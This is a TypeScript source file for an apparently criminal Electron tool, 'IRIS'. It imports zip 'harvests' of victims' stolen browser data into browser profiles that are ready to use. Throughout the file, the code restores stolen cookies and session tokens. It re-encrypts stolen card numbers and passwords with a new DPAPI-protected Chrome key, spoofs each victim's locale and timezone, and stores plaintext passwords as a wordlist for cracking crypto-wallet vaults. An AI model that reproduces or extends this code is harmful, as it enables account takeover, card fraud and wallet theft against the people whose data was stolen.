import crypto from "crypto";
import fs from "fs";
import path from "path";
import { execFileSync } from "child_process";
import Database from "better-sqlite3";
import { app } from "electron";
import { CookieParser } from "../cookies";
import { openZip, zipNeedsPassword, type ZipArchive } from "../cookies/zipArchive";
import { cookiesRepository, extensionsRepository, foldersRepository, profilesRepository } from "../db/repositories";
import { FingerprintGenerator } from "../fingerprint";
import { findCountry } from "../../shared/geo";
import { clampProfileName } from "../../shared/limits";
import {
  browserIcon,
  machineProfileTitle,
  shortProfileTag,
  uniqueProfileName
} from "../../shared/browserBrand";
import type { FingerprintGeo } from "@shared/fingerprint";
import {
  applyLanguageList,
  applySourceOs,
  firstLanguage,
  isBoundGoogleSession,
  localeFromPreferences,
  timezoneForOffset
} from "./locale";
import type {
  BrowserDataBulkImportOptions,
  BrowserDataBulkImportResult,
  BrowserDataBulkProfileResult,
  BrowserDataCatalog,
  BrowserDataImportOptions,
  BrowserDataImportResult,
  BrowserDataProfile
} from "@shared/browserData";

const DATA_ROOT_FILES = new Set([
  "History",
  "Bookmarks",
  "Web Data",
  "Preferences",
  "Secure Preferences",
  "Login Data",
  "Login Data For Account",
  "Favicons",
  "Top Sites",
  "Shortcuts"
]);

// Per-origin session stores. IndexedDB and extension storage often hold the
// token an SPA or bank dashboard checks before showing a signed-in view.
const STORAGE_DIRS = [
  "Local Storage",
  "Session Storage",
  "IndexedDB",
  "Local Extension Settings",
  "Service Worker"
];

function normalize(name: string): string {
  return name.replace(/\\/g, "/");
}

function numberOrZero(value: unknown): number {
  const n = Number(value);
  return Number.isFinite(n) ? n : 0;
}

function profileNames(preferences: any): { displayName?: string; accountName?: string } {
  const name = preferences?.profile?.name;
  const account = Array.isArray(preferences?.account_info)
    ? preferences.account_info[0]
    : preferences?.account_info;
  return {
    displayName:
      typeof name === "string" && name.trim() ? name.trim() : undefined,
    accountName:
      account && typeof account.full_name === "string" && account.full_name.trim()
        ? account.full_name.trim()
        : undefined
  };
}

async function readJsonEntry(zip: ZipArchive, entryName: string): Promise<any> {
  // Compress-Archive on Windows can store "Chrome\Default\cookies.json", so
  // the archive normalises separators on both sides.
  if (!zip.has(entryName)) return null;
  try {
    // PowerShell's UTF8 writer adds a BOM; Chrome does not. Strip it so a
    // hand-made or older harvest still yields a Preferences object.
    const text = (await zip.read(entryName)).toString("utf8").replace(/^\uFEFF/, "");
    return JSON.parse(text);
  } catch {
    return null;
  }
}

function findManifestDir(root: string): string | undefined {
  if (fs.existsSync(path.join(root, "manifest.json"))) return root;
  for (const entry of fs.readdirSync(root, { withFileTypes: true })) {
    if (!entry.isDirectory()) continue;
    const candidate = path.join(root, entry.name);
    if (fs.existsSync(path.join(candidate, "manifest.json"))) return candidate;
  }
  return undefined;
}

function readManifestName(manifestDir: string): string | undefined {
  try {
    const manifest = JSON.parse(fs.readFileSync(path.join(manifestDir, "manifest.json"), "utf8"));
    let name = String(manifest.name || "");
    if (/^__MSG_(.+)__$/.test(name)) {
      const key = name.match(/^__MSG_(.+)__$/)![1];
      const locale = manifest.default_locale || "en";
      const messagesPath = path.join(manifestDir, "_locales", locale, "messages.json");
      if (fs.existsSync(messagesPath)) {
        const messages = JSON.parse(fs.readFileSync(messagesPath, "utf8"));
        const found = Object.keys(messages).find((k) => k.toLowerCase() === key.toLowerCase());
        if (found && messages[found]?.message) name = String(messages[found].message);
      }
    }
    return name || undefined;
  } catch {
    return undefined;
  }
}

/**
 * Chrome's Local State keeps a random 32-byte AES key, DPAPI-protected for the
 * current Windows user. Encrypt/decrypt it here so the copied Web Data and
 * Login Data rows can be rewritten with a key this machine's Chrome can read.
 */
function dpapiProtect(key: Buffer): Buffer {
  // Electron's safeStorage is not interchangeable here: it wraps its own
  // AES-GCM key, while Chrome's Local State holds a bare DPAPI blob. Use
  // Windows DPAPI directly so Chrome can read the key we write.
  const script = [
    "$ErrorActionPreference='Stop'",
    "Add-Type -AssemblyName System.Security",
    `$b=[Convert]::FromBase64String('${key.toString("base64")}')`,
    "$p=[Security.Cryptography.ProtectedData]::Protect($b,$null,[Security.Cryptography.DataProtectionScope]::CurrentUser)",
    "[Convert]::ToBase64String($p)"
  ].join(";");
  const out = execFileSync(
    "powershell.exe",
    ["-NoProfile", "-NonInteractive", "-Command", script],
    { encoding: "utf8", windowsHide: true }
  );
  return Buffer.from(out.trim(), "base64");
}

function dpapiUnprotect(blob: Buffer): Buffer {
  const script = [
    "$ErrorActionPreference='Stop'",
    "Add-Type -AssemblyName System.Security",
    `$b=[Convert]::FromBase64String('${blob.toString("base64")}')`,
    "$p=[Security.Cryptography.ProtectedData]::Unprotect($b,$null,[Security.Cryptography.DataProtectionScope]::CurrentUser)",
    "[Convert]::ToBase64String($p)"
  ].join(";");
  const out = execFileSync(
    "powershell.exe",
    ["-NoProfile", "-NonInteractive", "-Command", script],
    { encoding: "utf8", windowsHide: true }
  );
  return Buffer.from(out.trim(), "base64");
}

/** Chrome v10 AES-256-GCM: "v10" + 12-byte nonce + ciphertext + 16-byte tag. */
function encryptV10(key: Buffer, plaintext: Buffer): Buffer {
  const nonce = crypto.randomBytes(12);
  const cipher = crypto.createCipheriv("aes-256-gcm", key, nonce);
  const body = Buffer.concat([cipher.update(plaintext), cipher.final()]);
  return Buffer.concat([Buffer.from("v10"), nonce, body, cipher.getAuthTag()]);
}

export class BrowserDataService {
  async inspectZip(zipPath: string, password?: string): Promise<BrowserDataCatalog> {
    const zipName = path.basename(zipPath);
    if (!password && (await zipNeedsPassword(zipPath))) {
      // Listing works, but nothing can be read until the user supplies the key.
      return { zipPath, zipName, profiles: [], locked: true };
    }
    const zip = await openZip(zipPath, password);
    try {
      return await this.inspectArchive(zip, zipPath, zipName);
    } finally {
      await zip.close();
    }
  }

  private async inspectArchive(zip: ZipArchive, zipPath: string, zipName: string): Promise<BrowserDataCatalog> {
    const manifest = (await readJsonEntry(zip, "manifest.json")) || {};
    const profiles: BrowserDataProfile[] = [];

    const fromManifest = Array.isArray(manifest.browsers) ? manifest.browsers : [];
    for (const row of fromManifest) {
      if (!row || !row.folder) continue;
      profiles.push({
        folder: String(row.folder),
        browser: String(row.browser || row.folder.split("/")[0] || "Browser"),
        profile: String(row.profile || row.folder.split("/")[1] || "Profile"),
        cookies: numberOrZero(row.cookies),
        history: numberOrZero(row.history),
        bookmarks: numberOrZero(row.bookmarks),
        downloads: numberOrZero(row.downloads),
        autofill: numberOrZero(row.autofill),
        cards: numberOrZero(row.cards),
        addresses: numberOrZero(row.addresses),
        extensions: numberOrZero(row.extensions),
        passwords: numberOrZero(row.passwords),
        hasData: false,
        locale: typeof row.locale === "string" && row.locale.trim() ? row.locale.trim() : undefined,
        languages: typeof row.languages === "string" && row.languages.trim() ? row.languages.trim() : undefined,
        timezone: typeof row.timezone === "string" && row.timezone.trim() ? row.timezone.trim() : undefined,
        utcOffsetMinutes: Number.isFinite(Number(row.utcOffsetMinutes)) ? Number(row.utcOffsetMinutes) : undefined,
        boundSession: Boolean(row.boundSession)
      });
    }

    // A zip without a manifest (or a hand-made one) still works: discover
    // <browser>/<profile>/cookies.json entries.
    if (profiles.length === 0) {
      const seen = new Set<string>();
      for (const entry of zip.entries) {
        const name = entry.name;
        const match = name.match(/^([^/]+)\/([^/]+)\/cookies\.json$/);
        if (!match) continue;
        const folder = `${match[1]}/${match[2]}`;
        if (seen.has(folder)) continue;
        seen.add(folder);
        profiles.push({
          folder,
          browser: match[1],
          profile: match[2],
          cookies: 0,
          history: 0,
          bookmarks: 0,
          downloads: 0,
          autofill: 0,
          cards: 0,
          addresses: 0,
          extensions: 0,
          passwords: 0,
          hasData: false
        });
      }
    }

    const entryNames = zip.entries.map((entry) => entry.name);
    for (const profile of profiles) {
      const prefix = `${profile.folder}/data/`;
      profile.hasData = entryNames.some((name) => name.startsWith(prefix));

      let cookieList: any[] | undefined;
      if (profile.cookies === 0 || profile.boundSession === undefined) {
        const cookies = await readJsonEntry(zip, `${profile.folder}/cookies.json`);
        cookieList = Array.isArray(cookies) ? cookies : cookies?.cookies;
        if (Array.isArray(cookieList) && profile.cookies === 0) profile.cookies = cookieList.length;
      }

      // Preferences carries both the victim's language and the browser
      // profile's display name. Read it even when the manifest supplied a
      // locale, so imports get a human title instead of "Chrome · Profile 2".
      const preferences = await readJsonEntry(zip, `${profile.folder}/data/Preferences`);
      if (preferences) {
        if (!profile.locale) {
          const intl = localeFromPreferences(preferences);
          if (intl) {
            profile.locale = intl.locale;
            profile.languages = intl.languages;
          }
        }
        const names = profileNames(preferences);
        if (names.displayName) profile.displayName = names.displayName;
        if (names.accountName) profile.accountName = names.accountName;
      }

      if (profile.boundSession === undefined && Array.isArray(cookieList)) {
        profile.boundSession = isBoundGoogleSession(cookieList);
      }
    }

    return {
      zipPath,
      zipName,
      hostname: manifest.hostname,
      os: typeof manifest.os === "string" ? manifest.os : undefined,
      collectedAt: manifest.collectedAt,
      profiles
    };
  }

  /** Build the locale/timezone the victim actually used. */
  private geoFromProfile(profile: BrowserDataProfile): FingerprintGeo | undefined {
    const locale = firstLanguage(profile.locale) || firstLanguage(profile.languages);
    if (!locale) return undefined;
    const normalized = locale.replace(/_/g, "-");
    const countryCode = normalized.split("-").pop()?.toUpperCase();
    const country = findCountry(countryCode);
    const timezone =
      profile.timezone || country?.timezone || timezoneForOffset(profile.utcOffsetMinutes);
    return { locale: normalized, timezone, country: country?.name };
  }

  /** Expected egress geography for the profile's country tag. */
  private expectedGeoFromProfile(
    profile: BrowserDataProfile,
    geo?: FingerprintGeo
  ): Record<string, unknown> | undefined {
    const locale = geo?.locale || firstLanguage(profile.locale);
    if (!locale) return undefined;
    const countryCode = locale.split("-").pop()?.toUpperCase();
    const country = findCountry(countryCode);
    if (!countryCode && !geo?.timezone) return undefined;
    return {
      country: country?.name || geo?.country,
      countryCode,
      timezone: geo?.timezone || country?.timezone
    };
  }

  /**
   * Import every browser/profile in a harvest zip as its own IRIS profile.
   * Browsers are grouped into folders so Chrome's "Default", "Profile 2"…
   * and Firefox's default release do not all land in one flat list.
   */
  async importAllFromZip(options: BrowserDataBulkImportOptions): Promise<BrowserDataBulkImportResult> {
    const catalog = await this.inspectZip(options.zipPath, options.password);
    const wanted = new Set((options.folders || []).map((folder) => normalize(folder)));
    const selected = catalog.profiles.filter(
      (profile) => wanted.size === 0 || wanted.has(normalize(profile.folder))
    );
    const groupName =
      (options.groupName || catalog.hostname || catalog.zipName.replace(/\.zip$/i, "")).trim() || "Browser harvest";
    const result: BrowserDataBulkImportResult = { groupName, profiles: [], warnings: [] };

    if (selected.length === 0) {
      result.warnings.push(
        catalog.locked
          ? "That zip is password protected. Enter its password and import again."
          : "That zip has no browser profiles IRIS can read."
      );
      return result;
    }

    const existingProfiles = profilesRepository.list();
    const names = new Set(existingProfiles.map((profile) => profile.name.toLowerCase()));
    const folders = foldersRepository.list();
    const folderByBrowser = new Map<string, string>();
    const folderColors: Record<string, string> = {
      chrome: "#f59e0b",
      chromium: "#f59e0b",
      edge: "#0ea5e9",
      brave: "#f97316",
      firefox: "#f97316",
      opera: "#ef4444",
      vivaldi: "#ef4444",
      yandex: "#ef4444"
    };

    const ensureFolder = (browser: string): string => {
      const key = browser.toLowerCase();
      const cached = folderByBrowser.get(key);
      if (cached) return cached;
      const name = `${groupName} · ${browser}`;
      const existing = folders.find((folder) => folder.name.toLowerCase() === name.toLowerCase());
      const folder = existing || foldersRepository.create({ name, color: folderColors[key] || "#6366f1" });
      if (!existing) folders.push(folder);
      folderByBrowser.set(key, folder.id);
      return folder.id;
    };

    const generator = new FingerprintGenerator();

    for (const profile of selected) {
      try {
        // Title with the machine or the person, never the browser engine.
        // The browser is already conveyed by the logo and the folder.
        const genericName =
          !profile.displayName || /^your chrome$/i.test(profile.displayName);
        const baseName =
          profile.accountName || (!genericName ? profile.displayName : "");
        const rawName =
          baseName ||
          (groupName && selected.length > 1
            ? machineProfileTitle(groupName, shortProfileTag(profile.profile))
            : groupName || `${profile.browser} ${profile.profile}`);
        const expectedName = clampProfileName(rawName) || rawName;
        // Re-importing the same harvest refreshes the existing profiles
        // instead of creating "Chrome · Default (2)" every time.
        const already = existingProfiles.find(
          (existing) =>
            existing.machine_hostname === groupName &&
            existing.source_browser === profile.browser.toLowerCase() &&
            existing.name === expectedName
        );
        const name = already ? already.name : uniqueProfileName(expectedName, names);
        if (!already) names.add(name.toLowerCase());
        const geo = this.geoFromProfile(profile);
        const fingerprint = applyLanguageList(
          applySourceOs(generator.generate("random", undefined, undefined, geo), catalog.os),
          profile.languages || profile.locale
        );
        const expectedGeo = this.expectedGeoFromProfile(profile, geo);
        const created =
          already ||
          profilesRepository.create({
            name,
            note: `Imported from ${catalog.zipName}${catalog.hostname ? ` on ${catalog.hostname}` : ""}\nBrowser: ${profile.browser}\nProfile: ${profile.profile}\nSource folder: ${profile.folder}${
              geo ? `\nLanguage: ${geo.locale}${geo.timezone ? ` · ${geo.timezone}` : ""}` : ""
            }`,
            folder_id: ensureFolder(profile.browser),
            status: "stopped",
            // A stored manual fingerprint makes every Start reuse the
            // victim's language/timezone instead of drawing a new one.
            fingerprint_mode: geo ? "manual" : "random",
            fingerprint_json: JSON.stringify(fingerprint),
            expected_geo_json: expectedGeo ? JSON.stringify(expectedGeo) : undefined,
            source_browser: profile.browser.toLowerCase(),
            machine_hostname: groupName,
            imported_at: Date.now(),
            icon: browserIcon(profile.browser)
          });
        if (already) {
          // A re-import refreshes the profile. Replace the old random
          // fingerprint so the victim's language/timezone is used from now on.
          profilesRepository.update(already.id, {
            fingerprint_mode: geo ? "manual" : already.fingerprint_mode,
            fingerprint_json: JSON.stringify(fingerprint),
            expected_geo_json: expectedGeo ? JSON.stringify(expectedGeo) : already.expected_geo_json,
            icon: browserIcon(profile.browser)
          });
        } else {
          existingProfiles.push(created);
        }

        const imported = await this.importFromZip({
          zipPath: options.zipPath,
          password: options.password,
          folder: profile.folder,
          profileId: created.id,
          copyHistory: options.copyHistory,
          copyBookmarks: options.copyBookmarks,
          copyAutofill: options.copyAutofill,
          copyExtensions: options.copyExtensions,
          copyStorage: options.copyStorage,
          importCookies: options.importCookies
        });

        try {
          const dir = path.join(app.getPath("userData"), "profiles", created.id);
          fs.mkdirSync(dir, { recursive: true });
          fs.writeFileSync(path.join(dir, "cookies-pending"), String(Date.now()), "utf8");
        } catch {
          // The cookies are already in the DB; the marker only forces the next
          // launch to apply them over Chrome's own jar.
        }

        const row: BrowserDataBulkProfileResult = {
          profileId: created.id,
          name,
          folder: profile.folder,
          browser: profile.browser,
          profile: profile.profile,
          imported
        };
        result.profiles.push(row);
        if (profile.boundSession) {
          result.warnings.push(
            `${profile.folder}: Google's session is device-bound (Chrome 146+). Google may ask you to sign in again on this machine; sign in once inside IRIS (or re-harvest with Device Bound Sessions disabled) for a portable session.`
          );
        }
        result.warnings.push(...imported.warnings.map((warning) => `${profile.folder}: ${warning}`));
      } catch (error: any) {
        result.warnings.push(`${profile.folder}: ${error?.message || error}`);
      }
    }

    return result;
  }

  async importFromZip(options: BrowserDataImportOptions): Promise<BrowserDataImportResult> {
    const zip = await openZip(options.zipPath, options.password);
    try {
      return await this.importFromArchive(zip, options);
    } finally {
      await zip.close();
    }
  }

  private async importFromArchive(zip: ZipArchive, options: BrowserDataImportOptions): Promise<BrowserDataImportResult> {
    const prefix = `${normalize(options.folder).replace(/\/+$/, "")}/`;
    const result: BrowserDataImportResult = {
      filesCopied: 0,
      bytesCopied: 0,
      cookiesAdded: 0,
      cookiesUpdated: 0,
      cookiesSkipped: 0,
      extensionsImported: 0,
      history: 0,
      bookmarks: 0,
      autofill: 0,
      cards: 0,
      addresses: 0,
      passwords: 0,
      wallets: [],
      warnings: []
    };

    const profile = profilesRepository.getById(options.profileId);
    if (!profile) throw new Error("Profile not found");

    const targetDefault = path.join(
      app.getPath("userData"),
      "profiles",
      options.profileId,
      "chrome-data",
      "Default"
    );
    fs.mkdirSync(targetDefault, { recursive: true });

    const copyHistory = options.copyHistory !== false;
    const copyBookmarks = options.copyBookmarks !== false;
    const copyAutofill = options.copyAutofill !== false;
    const copyExtensions = options.copyExtensions !== false;
    const copyStorage = options.copyStorage !== false;

    // Firefox stores are NSS/SQLite files Chrome cannot read; its cookies and
    // bookmarks are imported separately, so only Chromium gets the native copy.
    const browserName = options.folder.split("/")[0].toLowerCase();
    const isChromium = ["chrome", "chrome beta", "chromium", "edge", "brave", "avast", "opera", "opera gx", "vivaldi", "yandex"].includes(browserName);

    for (const entry of zip.entries) {
      if (!isChromium) break;
      if (entry.directory) continue;
      const entryName = entry.name;
      if (!entryName.startsWith(`${prefix}data/`)) continue;
      const relative = entryName.slice(`${prefix}data/`.length);
      const top = relative.split("/")[0];

      if (top === "History" && !copyHistory) continue;
      if (top === "Bookmarks" && !copyBookmarks) continue;
      if (top === "Web Data" && !copyAutofill) continue;
      if (top === "Extensions" && !copyExtensions) continue;
      if (STORAGE_DIRS.includes(top) && !copyStorage) continue;
      if (!DATA_ROOT_FILES.has(top) && top !== "Extensions" && !STORAGE_DIRS.includes(top)) {
        // Unknown file: still copy it so future Chrome data is not lost.
      }

      const destination = path.join(targetDefault, ...relative.split("/"));
      fs.mkdirSync(path.dirname(destination), { recursive: true });
      const data = await zip.read(entryName);
      fs.writeFileSync(destination, data);
      result.filesCopied++;
      result.bytesCopied += data.length;
    }

    if (copyExtensions) {
      result.extensionsImported = await this.importExtensions(zip, prefix, options.profileId, result);
    }

    if (options.importCookies !== false) {
      const cookiesJson = await readJsonEntry(zip, `${prefix}cookies.json`);
      const rawList = Array.isArray(cookiesJson) ? cookiesJson : cookiesJson?.cookies;
      let parsed = null;
      if (Array.isArray(rawList)) {
        const content = JSON.stringify({ cookies: rawList, origins: [] });
        parsed = await new CookieParser().parse(content, "cookies.json");
      } else if (zip.has(`${prefix}cookies.txt`)) {
        const text = await zip.read(`${prefix}cookies.txt`);
        parsed = await new CookieParser().parse(text.toString("utf8"), "cookies.txt");
      }
      if (parsed) {
        const imported = cookiesRepository.batchUpsert(options.profileId, parsed.cookies, "overwrite");
        result.cookiesAdded = imported.added;
        result.cookiesUpdated = imported.updated;
        result.cookiesSkipped = imported.skipped;
      }
    }

    const history = await readJsonEntry(zip, `${prefix}history.json`);
    if (Array.isArray(history)) result.history = history.length;
    const bookmarks = await readJsonEntry(zip, `${prefix}bookmarks.json`);
    if (Array.isArray(bookmarks)) {
      result.bookmarks = bookmarks.length;
      if (bookmarks.length > 0) {
        const mapped = bookmarks
          .filter((item: any) => item && item.url)
          .slice(0, 5000)
          .map((item: any) => ({ name: String(item.name || item.url), url: String(item.url) }));
        if (mapped.length > 0) {
          profilesRepository.update(options.profileId, { bookmarks_json: JSON.stringify(mapped) });
        }
      }
    }
    const autofill = await readJsonEntry(zip, `${prefix}autofill.json`);
    if (Array.isArray(autofill)) result.autofill = autofill.length;
    const cards = await readJsonEntry(zip, `${prefix}cards.json`);
    const addresses = await readJsonEntry(zip, `${prefix}addresses.json`);
    if (Array.isArray(addresses)) result.addresses = addresses.length;
    const passwords = await readJsonEntry(zip, `${prefix}passwords.json`);

    // The native Web Data / Login Data files were encrypted with the source
    // machine's Chrome key. Rewrite their rows with this profile's key so the
    // first launch already sees the cards and saved logins.
    if (isChromium) {
      try {
        const key = this.ensureChromeKey(targetDefault);
        if (key) {
          result.cards = this.importCards(targetDefault, key, cards, result);
          result.passwords = this.importPasswords(targetDefault, key, passwords, result);
        }
      } catch (error: any) {
        result.warnings.push(`Card/password re-encryption failed: ${error?.message || error}`);
      }
    } else {
      if (Array.isArray(cards)) result.cards = cards.length;
      if (Array.isArray(passwords)) result.passwords = passwords.length;
    }

    // Keep the plaintext harvest logins next to the profile. Chrome stores its
    // Login Data encrypted, so this file is what the wallet-vault panel uses
    // as a ready-made wordlist when a wallet password is reused.
    if (Array.isArray(passwords) && passwords.length > 0) {
      try {
        const dir = path.join(app.getPath("userData"), "profiles", options.profileId);
        fs.mkdirSync(dir, { recursive: true });
        const plain = passwords
          .map((item: any) => ({
            url: String(item?.url || ""),
            user: String(item?.user || item?.username || ""),
            password: String(item?.password || "")
          }))
          .filter((item) => item.password.length > 0);
        fs.writeFileSync(
          path.join(dir, "harvest-passwords.json"),
          JSON.stringify(plain, null, 2),
          "utf8"
        );
      } catch {
        // The panel can still accept a wordlist by hand.
      }
    }

    return result;
  }

  /** Read or create the profile's Local State key, returning its raw bytes. */
  private ensureChromeKey(targetDefault: string): Buffer | null {
    const chromeData = path.dirname(targetDefault);
    const localStatePath = path.join(chromeData, "Local State");
    let state: any = {};
    if (fs.existsSync(localStatePath)) {
      try {
        state = JSON.parse(fs.readFileSync(localStatePath, "utf8")) || {};
      } catch {
        state = {};
      }
    }

    const existing = state?.os_crypt?.encrypted_key;
    if (typeof existing === "string" && existing.length > 0) {
      try {
        const key = dpapiUnprotect(Buffer.from(existing, "base64"));
        if (key.length === 32) return key;
      } catch {
        // Fall through and mint a new key.
      }
    }

    // 24 random bytes -> 32 base64 characters, so the key survives the
    // UTF-8 round-trip through DPAPI unchanged.
    const key = Buffer.from(crypto.randomBytes(24).toString("base64"), "utf8");
    const protectedKey = dpapiProtect(key);
    state = state && typeof state === "object" ? state : {};
    state.os_crypt = {
      ...(state.os_crypt && typeof state.os_crypt === "object" ? state.os_crypt : {}),
      encrypted_key: protectedKey.toString("base64"),
      audit_enabled: state?.os_crypt?.audit_enabled ?? true
    };
    fs.mkdirSync(chromeData, { recursive: true });
    fs.writeFileSync(localStatePath, JSON.stringify(state));
    return key;
  }

  private importCards(
    targetDefault: string,
    key: Buffer,
    cards: any,
    result: BrowserDataImportResult
  ): number {
    if (!Array.isArray(cards) || cards.length === 0) return 0;
    const dbPath = path.join(targetDefault, "Web Data");
    if (!fs.existsSync(dbPath)) return 0;

    let imported = 0;
    const db = new Database(dbPath);
    try {
      const columns = new Set(
        (db.prepare("PRAGMA table_info(credit_cards)").all() as any[]).map((row) => row.name)
      );
      if (!columns.has("guid") || !columns.has("card_number_encrypted")) return 0;
      const update = db.prepare("UPDATE credit_cards SET card_number_encrypted = ? WHERE guid = ?");
      for (const card of cards) {
        if (!card || card.decrypted === false) continue;
        const number = String(card.card_number || "").trim();
        if (!number) continue;
        const blob = encryptV10(key, Buffer.from(number, "utf8"));
        const info = update.run(blob, String(card.guid || ""));
        if (info.changes > 0) imported += info.changes;
      }
    } finally {
      db.close();
    }
    return imported;
  }

  private importPasswords(
    targetDefault: string,
    key: Buffer,
    passwords: any,
    result: BrowserDataImportResult
  ): number {
    if (!Array.isArray(passwords) || passwords.length === 0) return 0;

    // Chrome 127+ keeps most logins in "Login Data For Account" and leaves
    // "Login Data" empty, so both stores have to be updated. Anything not
    // already present is inserted into the local "Login Data" store, which
    // Chrome shows even when the profile is not signed in.
    let imported = 0;
    const chromeNow = (Date.now() + 11644473600000) * 1000;
    const stores: Array<{ db: any; hasRow: any; update: any; insert: any; insertTail: any[] }> = [];
    for (const name of ["Login Data", "Login Data For Account"]) {
      const dbPath = path.join(targetDefault, name);
      if (!fs.existsSync(dbPath)) continue;

      const db = new Database(dbPath);
      const columns = new Set(
        (db.prepare("PRAGMA table_info(logins)").all() as any[]).map((row) => row.name)
      );
      if (!columns.has("origin_url") || !columns.has("username_value") || !columns.has("password_value")) {
        db.close();
        continue;
      }
      const hasRow = db.prepare("SELECT 1 AS found FROM logins WHERE origin_url = ? AND username_value = ? LIMIT 1");
      const update = db.prepare(
        "UPDATE logins SET password_value = ? WHERE origin_url = ? AND username_value = ?"
      );
      let insert: any = null;
      let insertTail: any[] = [];
      if (name === "Login Data" && columns.has("signon_realm")) {
        const required = ["origin_url", "username_value", "password_value", "signon_realm", "date_created"];
        const optional: Array<[string, string, any]> = [
          ["blacklisted_by_user", "0", null],
          ["scheme", "0", null],
          ["date_last_used", "0", null],
          ["date_password_modified", "?", chromeNow],
          ["sharing_notification_displayed", "0", null],
          ["date_last_filled", "0", null],
          ["actor_login_approved", "0", null]
        ];
        const names = [...required];
        const values = ["?", "?", "?", "?", "?"];
        const tail: any[] = [];
        for (const [column, token, value] of optional) {
          if (!columns.has(column)) continue;
          names.push(column);
          values.push(token);
          if (token === "?") tail.push(value);
        }
        insert = db.prepare(
          `INSERT INTO logins (${names.join(", ")}) VALUES (${values.join(", ")})`
        );
        insertTail = tail;
      }
      stores.push({ db, hasRow, update, insert, insertTail });
    }

    try {
      for (const login of passwords) {
        if (!login || login.source === "firefox") continue;
        const password = String(login.password || "");
        if (!password) continue;
        const url = String(login.url || "");
        const user = String(login.user || "");
        const blob = encryptV10(key, Buffer.from(password, "utf8"));

        let touched = 0;
        for (const store of stores) {
          touched += store.update.run(blob, url, user).changes;
        }

        // The account store is only surfaced when the profile is signed in,
        // so always keep a copy in the local store Chrome reads offline.
        const local = stores.find((store) => store.insert);
        if (local && !local.hasRow.get(url, user)) {
          local.insert.run(url, user, blob, url, chromeNow, ...local.insertTail);
          touched += 1;
        }
        if (touched > 0) imported++;
      }
    } finally {
      for (const store of stores) store.db.close();
    }
    return imported;
  }

  private async importExtensions(
    zip: ZipArchive,
    prefix: string,
    profileId: string,
    result: BrowserDataImportResult
  ): Promise<number> {
    const root = `${prefix}data/Extensions/`;
    const ids = new Set<string>();
    for (const entry of zip.entries) {
      const name = entry.name;
      if (!name.startsWith(root)) continue;
      const rest = name.slice(root.length);
      const id = rest.split("/")[0];
      if (id) ids.add(id);
    }

    // Wallets are 50-80 MB, so their code is not copied into the zip. The
    // manifest lists them; IRIS installs them from the Web Store on launch
    // and the harvested vault store supplies the locked wallet data.
    const listed = await readJsonEntry(zip, `${prefix}extensions.json`);
    const walletEntries = (Array.isArray(listed) ? listed : []).filter(
      (item: any) => item && item.wallet && item.id
    );

    if (ids.size === 0 && walletEntries.length === 0) return 0;

    const cacheRoot = path.join(app.getPath("userData"), "extensions", "imported");
    const existing = extensionsRepository.list();
    const assignments = new Set(
      extensionsRepository.assignmentsForProfile(profileId).map((row) => row.extension_id)
    );
    let imported = 0;

    for (const id of ids) {
      const target = path.join(cacheRoot, id, "unpacked");
      fs.rmSync(target, { recursive: true, force: true });
      fs.mkdirSync(target, { recursive: true });

      for (const entry of zip.entries) {
        if (entry.directory) continue;
        const name = entry.name;
        if (!name.startsWith(`${root}${id}/`)) continue;
        const relative = name.slice(`${root}${id}/`.length);
        const destination = path.join(target, ...relative.split("/"));
        fs.mkdirSync(path.dirname(destination), { recursive: true });
        fs.writeFileSync(destination, await zip.read(name));
      }

      const manifestDir = findManifestDir(target);
      if (!manifestDir) {
        result.warnings.push(`Extension ${id} has no manifest.json`);
        continue;
      }

      let record = existing.find((item) => item.path === manifestDir);
      if (!record) {
        const name = readManifestName(manifestDir) || id;
        const version = (() => {
          try {
            return String(JSON.parse(fs.readFileSync(path.join(manifestDir, "manifest.json"), "utf8")).version || "");
          } catch {
            return "";
          }
        })();
        record = extensionsRepository.create({
          name,
          version,
          source: "folder",
          path: manifestDir,
          url: `https://chromewebstore.google.com/detail/${id}`
        });
        existing.push(record);
      }
      if (!assignments.has(record.id)) {
        assignments.add(record.id);
        imported++;
      }
    }

    // Wallet code that was too large for the archive: install it by Web Store
    // id. Its storage was copied above, so the extension opens locked with the
    // victim's existing vault instead of a fresh "create wallet" screen.
    for (const item of walletEntries) {
      const id = String(item.id);
      result.wallets.push(String(item.name || id));
      if (ids.has(id)) continue;
      const url = `https://chromewebstore.google.com/detail/${id}`;
      let record = existing.find((entry) => entry.url === url);
      if (!record) {
        try {
          record = extensionsRepository.create({
            name: String(item.name || id),
            version: String(item.version || ""),
            source: "webstore",
            url
          });
          existing.push(record);
        } catch {
          continue;
        }
      }
      if (!assignments.has(record.id)) {
        assignments.add(record.id);
        imported++;
      }
    }

    if (assignments.size > 0) {
      extensionsRepository.setAssignments(profileId, Array.from(assignments));
    }
    return imported;
  }
}
